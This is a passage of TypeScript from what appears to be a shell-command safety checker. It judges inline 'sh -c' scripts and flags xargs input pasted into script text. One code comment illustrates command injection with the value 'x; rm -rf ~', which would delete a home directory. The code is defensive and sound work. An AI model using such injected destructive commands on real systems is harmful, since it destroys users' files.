  const names = new Set<number>()
  while (DOCKER_SWITCH.test(args[at] ?? "") || DOCKER_VALUE.test(args[at] ?? "")) {
    if (DOCKER_VALUE.test(args[at]!)) names.add(++at)
    at++
  }
  if (!args[at]?.startsWith("-")) names.add(at)
  return args.flatMap((arg, i) => (i > verb && !names.has(i) ? [[arg.replace(/^--entrypoint=/, ""), ...args.slice(i + 1)]] : []))
}

/** The answer for the commands of a shell's inline script. */
function judgeInlineScript(shell: string, script: string, ctx: EvalContext, args: string[] = []): EvalResult {
  if (!script) {
    return prompt(`${shell}: -c with empty script`, `"${shell} -c" with empty script`)
  }

  // xargs pastes its input into the script text before the shell reads it
  // (`xargs -I{} sh -c 'echo {}'`), so the input runs as code: `x; rm -rf ~`
  // is a command. It reaches a script safely only as an argument ("$1").
  if (script.includes(XARGS_INPUT)) {
    return prompt(`${shell}: xargs input in the script`, `"xargs" pastes its input into the "${shell} -c" script, where it runs as code`)
  }

  return judgeScript(script, ctx, allow(`${shell} -c: all commands safe`), args) ?? prompt(`${shell}: -c script parse failed`, `Could not parse inline "${shell} -c" script`)
}
